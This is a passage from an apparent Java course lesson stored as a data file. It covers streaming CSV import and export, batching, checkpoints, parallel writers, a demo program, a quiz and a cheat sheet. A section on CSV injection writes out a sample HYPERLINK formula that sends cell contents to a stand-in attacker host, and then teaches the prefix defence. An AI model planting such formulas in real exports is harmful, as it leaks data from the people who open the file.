      c: ['key', 'Commit per batch + idempotent upsert + checkpoint in the same transaction = safe to restart at any time.'], on: ['batch', 'sink'], o: { mem: { c: ['transaction: 1000 upserts + UPDATE job SET rows_done = 60,000,000', 'crash → restart → skip 60,000,000 records → continue', 'or: file → staging table → INSERT … SELECT'], hl: [0, 1] } }, note: 'INSERT INTO orders (…) VALUES (…) ON CONFLICT (id) DO UPDATE SET …', m: ['1 batch', 'resumable', '+0'] },
    { tag: 'CONCEPT', n: 'Export', h: 'Export: stream out of the database, quote, then rename',
      p: ['Export is the same pipeline backwards, and the memory trap moves to the **database side**: by default the PostgreSQL and MySQL drivers load the complete result into memory. In PostgreSQL set a fetch size and switch auto-commit off; with JPA use a stream and clear the session regularly. Write to a `BufferedWriter`, or directly to the HTTP response, so the download starts immediately.',
        'Quote a field if it contains a comma, a quote, `\\r` or `\\n`, and double the quotes inside. Use fixed formats: ISO dates, `toPlainString()` for `BigDecimal` (so `1E+3` never appears), and a point as the decimal separator. Write to a temporary name and rename after a successful close. If the file is for Excel, begin with the UTF-8 **BOM** (`\\uFEFF`), or Excel will show accented letters wrongly.'],
      c: ['tip', 'For an Excel audience, write \\uFEFF first. For programs, leave it out.'], on: ['sink', 'batch'], o: { mem: { c: ['fast, please → "fast, please"', 'say "hi"     → "say ""hi"""', 'new BigDecimal("1E+3").toPlainString() → 1000'], hl: [0, 1] } }, note: 'statement.setFetchSize(1000); connection.setAutoCommit(false);   // PostgreSQL: use a cursor', m: ['1 batch', 'streamed', 'rows / 1000'] },
    { tag: 'CASE', n: 'CSV injection', h: 'Security case: a customer called `=HYPERLINK(...)`',
      p: ['A user enters `=HYPERLINK("http://evil.example/?x="&A1,"Click")` as their company name. Months later an accountant exports customers to CSV and opens the file in Excel, which treats cells starting with `=`, `+`, `-` or `@` as **formulas**. The formula can send neighbouring cells to a foreign server, and older features could even start programs. The CSV is valid; the danger lies in who opens it.',
        'The usual defence, recommended by OWASP, is to prefix such cells with a single quote so the spreadsheet shows them as text. Be careful with numbers: `-19.90` starts with a minus sign and must remain a number, so check the pattern first, as the demo does. The prefix changes the data, so apply it only in exports meant for **people**, not in those read by programs.'],
      c: ['warn', 'Quoting a field does not stop formula injection: Excel removes the quotes and then evaluates the cell.'], bad: ['sink'], on: ['parse'], o: { mem: { c: ['=SUM(A1)  → \'=SUM(A1)     shown as text', '-19.90    → -19.90        a number, unchanged', '@cmd, +1+1, -1+1 → prefixed'], hl: [0, 1] } }, note: 'A6,\'=SUM(A1),2.60', m: ['-', 'escaped', '-'] },
    { tag: 'TRADE-OFF', n: 'Parallel?', h: 'Faster: where the time goes, and when threads help',
      p: ['Measure first. In most imports the **database** is the slow part, then parsing, and reading the disk comes last. Helpful steps, in this order: larger batches, the driver’s rewrite option, dropping or delaying secondary indexes during the load, and the bulk loader. Only after that does it pay to use several threads, each with its own connection and its own batches.',
        'For parallel writing, let one thread read and parse and pass batches to workers through a **bounded queue** (`ArrayBlockingQueue`). The bound matters: when the database is slower than the parser, an unbounded queue fills the heap with waiting batches, and you are back at the first problem. This limit is called **backpressure**. You also lose the order of rows, and the checkpoint becomes harder, since batches finish out of sequence.'],
      c: ['warn', 'An unbounded queue between a fast reader and a slow writer is readAllLines in disguise.'], on: ['batch', 'sink'], bad: ['read'], o: { mem: { c: ['reader → ArrayBlockingQueue(10 batches) → 4 writers', 'queue full → put() blocks → reader waits (backpressure)', 'memory: 10 batches + 4 in progress'], hl: [1] } }, note: 'BlockingQueue<List<Order>> queue = new ArrayBlockingQueue<>(10);', m: ['14 batches', 'unordered', 'parallel'], hub: [['sys', 'backpressure']] },
    { tag: 'INTERVIEW', n: 'Model answer', h: 'How to answer the 10 GB question in two minutes',
      p: ['“I stream the file with a `BufferedReader` and a real CSV parser, with an explicit charset, so memory does not depend on the file size. Each record becomes a typed object and is validated; errors are collected with row numbers up to a limit. Valid rows go into batches of about 1,000 and are written with a JDBC batch in one transaction per batch, including the final partial batch.”',
        '“Writes are upserts on a business key, and a checkpoint is committed with each batch, so a crash can be resumed. The upload itself only stores the file and returns **202 Accepted** with a job ID; a worker does the import and the client asks for progress. I would measure before adding threads, and use the database’s bulk loader if it is still too slow.” Then offer details on whichever part the interviewer picks.'],
      c: ['key', 'Stream, validate, batch, upsert, checkpoint, run in the background: six words that structure the answer.'], on: ['read', 'parse', 'batch', 'sink'], o: { mem: { c: ['POST /imports → 202 + job id', 'GET /imports/42 → {"done": 60000000, "errors": 12}', 'worker: stream → validate → batch → upsert + checkpoint'], hl: [0, 2] } }, note: 'stream · validate · batch · upsert · checkpoint · background job', m: ['constant', '100 M', '100 K'] },
    { tag: 'RECAP', n: 'Rule table', h: 'Import and export in one table',
      p: ['Never load the whole file: stream it, keep one batch, write it, forget it. Parse CSV with a library or a real state machine, because quotes, commas and line breaks defeat `split`. Collect errors by row, agree on all-or-nothing or partial import, flush the last batch, and make every batch safe to repeat.',
        'On the way out, stream from the database, quote correctly, protect spreadsheet users from formulas, and publish with a rename. That closes the I/O module: streams, files, channels, archives, and a pipeline that combines them. The next module is about turning **objects** into bytes: Java serialization and its dangers, JSON with Jackson, XML, and IDs.'],
      c: ['key', 'Constant memory, correct parsing, batched idempotent writes, safe export.'], on: ['read', 'parse', 'batch', 'sink'], o: { mem: { hl: [0, 1, 2, 3, 4] } }, note: 'BufferedReader · RFC 4180 · 1000 per batch · ON CONFLICT · checkpoint · ATOMIC_MOVE', m: ['constant', 'all', 'few'],
      table: [['Concern', 'Do', 'Avoid'], ['Memory', 'stream + one batch', 'readAllLines, toList, sorted'], ['Parsing', 'library or state machine', 'split(",")'], ['Encoding', 'explicit charset, handle the BOM', 'platform default'], ['Errors', 'row number + reason, capped', 'stop at the first one'], ['Writing', 'JDBC batch, commit per batch', 'one INSERT per row'], ['Last rows', 'flush after the loop', 'forgetting the partial batch'], ['Restart', 'upsert + checkpoint', 'one giant transaction'], ['Export', 'quote, guard formulas, rename', 'joining with commas'], ['Parallelism', 'bounded queue', 'unbounded queue']] },
  ],
  code: { title: 'JAVA', name: 'Main.java', noviz: true, note: 'A streaming RFC 4180 parser, validation by row, batches of two (so that you can see them), and an escaped export.', src: `import java.io.*;
import java.math.BigDecimal;
import java.util.*;
import java.util.function.Consumer;

public class Main {
    /** Streams RFC 4180 CSV: quoted fields, doubled quotes, commas and line breaks inside quotes. */
    static void parse(Reader source, Consumer<List<String>> row) throws IOException {
        PushbackReader in = new PushbackReader(new BufferedReader(source));
        List<String> fields = new ArrayList<>();
        StringBuilder cell = new StringBuilder();
        boolean quoted = false, any = false;
        for (int c; (c = in.read()) != -1; ) {
            any = true;
            if (quoted) {
                if (c != '"') { cell.append((char) c); continue; }
                int next = in.read();
                if (next == '"') cell.append('"');               // "" is an escaped quote
                else { quoted = false; if (next != -1) in.unread(next); }
            } else if (c == '"') {
                quoted = true;
            } else if (c == ',') {
                fields.add(cell.toString()); cell.setLength(0);
            } else if (c == '\\n') {
                fields.add(cell.toString()); cell.setLength(0);
                row.accept(fields); fields = new ArrayList<>(); any = false;
            } else if (c != '\\r') {
                cell.append((char) c);
            }
        }
        if (quoted) throw new IOException("unclosed quote");
        if (any) { fields.add(cell.toString()); row.accept(fields); }   // last line without a newline
    }

    static String escape(String s) {
        if (!s.isEmpty() && "=+-@".indexOf(s.charAt(0)) >= 0 && !s.matches("-?\\\\d+(\\\\.\\\\d+)?")) s = "'" + s;   // formula injection
        return s.matches("(?s).*[\\",\\r\\n].*") ? "\\"" + s.replace("\\"", "\\"\\"") + "\\"" : s;
    }

    record Order(String id, String note, BigDecimal amount) {
        static Order of(List<String> f) {
            if (f.size() != 3) throw new IllegalArgumentException("expected 3 fields, got " + f.size());
            return new Order(f.get(0), f.get(1), new BigDecimal(f.get(2)));
        }
    }

    public static void main(String[] args) throws IOException {
        String csv = "id,note,amount\\r\\nA1,\\"fast, please\\",19.90\\r\\nA2,\\"say \\"\\"hi\\"\\"\\",5.00\\r\\nA3,oops\\r\\n"
            + "A4,\\"two\\nlines\\",7.50\\r\\nA5,=1+1,abc\\r\\nA6,=SUM(A1),2.60";

        List<String> errors = new ArrayList<>();
        List<Order> batch = new ArrayList<>();
        int[] rows = {0}, saved = {0};
        BigDecimal[] total = {BigDecimal.ZERO};
        StringWriter export = new StringWriter();
        Runnable flush = () -> {                                  // one database round trip per batch
            if (batch.isEmpty()) return;
            System.out.println("batch of " + batch.size() + " " + batch.stream().map(Order::id).toList());
            for (Order o : batch) {
                total[0] = total[0].add(o.amount());
                export.write(escape(o.id()) + "," + escape(o.note()) + "," + o.amount().toPlainString() + "\\n");
            }
            saved[0] += batch.size();
            batch.clear();
        };
        parse(new StringReader(csv), f -> {
            if (rows[0]++ == 0) return;                           // header
            try {
                batch.add(Order.of(f));
            } catch (IllegalArgumentException e) {                // NumberFormatException is one too
                errors.add("row " + rows[0] + ": " + (e instanceof NumberFormatException ? "bad amount " + f.get(2) : e.getMessage()));
            }
            if (batch.size() == 2) flush.run();
        });
        flush.run();                                              // the last, partial batch
        System.out.println("saved " + saved[0] + ", total " + total[0] + ", errors " + errors);
        System.out.print(export);
    }
}`, out: `batch of 2 [A1, A2]
batch of 2 [A4, A6]
saved 4, total 35.00, errors [row 4: expected 3 fields, got 2, row 6: bad amount abc]
A1,"fast, please",19.90
A2,"say ""hi""",5.00
A4,"two
lines",7.50
A6,'=SUM(A1),2.60` },
  quiz: [
    ['How many elements does `"a,b,,".split(",")` have?', ['4', '3', '2'], 2, 'Trailing empty strings are removed; split(",", -1) would give 4.'],
    ['What must the heap size of a good import depend on?', ['The batch size', 'The file size', 'The number of errors'], 0, 'Stream the file and keep one batch; cap the error list.'],
    ['Why put a limit on the queue between reader and writers?', ['It is faster', 'Otherwise a slow database lets waiting batches fill the heap', 'Queues require it'], 1, 'A bounded queue gives backpressure: the reader waits.'],
  ],
  cheat: ['Pipeline: read → parse → validate → batch → write → forget; memory = buffer + batch.', 'RFC 4180: quote fields with , " CR LF; double inner quotes; a record may span lines.', 'split(",") breaks on quotes and drops trailing empties (limit -1 keeps them).', 'Errors: row number + reason, capped; policy all-or-nothing or partial.', 'JDBC: addBatch/executeBatch, auto-commit off, 500–1000 rows, flush the last batch.', 'Restart: unique key + upsert + checkpoint in the same transaction, or a staging table.', 'Export: fetch size, toPlainString, ISO dates, \\uFEFF for Excel, prefix = + - @ for people, atomic rename.', 'Parallel writers need a bounded queue (backpressure).'],
}),
};
